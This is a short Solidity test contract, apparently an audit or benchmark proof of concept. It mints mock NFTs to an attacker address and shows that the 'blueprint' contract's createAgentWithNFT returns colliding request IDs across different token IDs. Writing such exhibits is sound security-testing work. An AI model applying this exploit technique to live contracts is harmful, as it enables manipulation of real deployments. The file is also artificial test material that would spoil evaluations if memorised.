// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_185_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        address attacker = vm.addr(0xA11CE);

        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        blueprint.setNFTContractAddress(address(nft));

        bytes32 pid = projectId;
        string memory proposal = "proposal";
        string memory url1 = "https://example.com/1";
        string memory url2 = "https://example.com/2";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createAgentWithNFT(pid, proposal, address(0), url1, 1);
        bytes32 req2 = blueprint.createAgentWithNFT(pid, proposal, address(0), url2, 2);
        vm.stopPrank();

        assertEq(req1, req2, "request IDs should collide across tokenIds");
    }
}
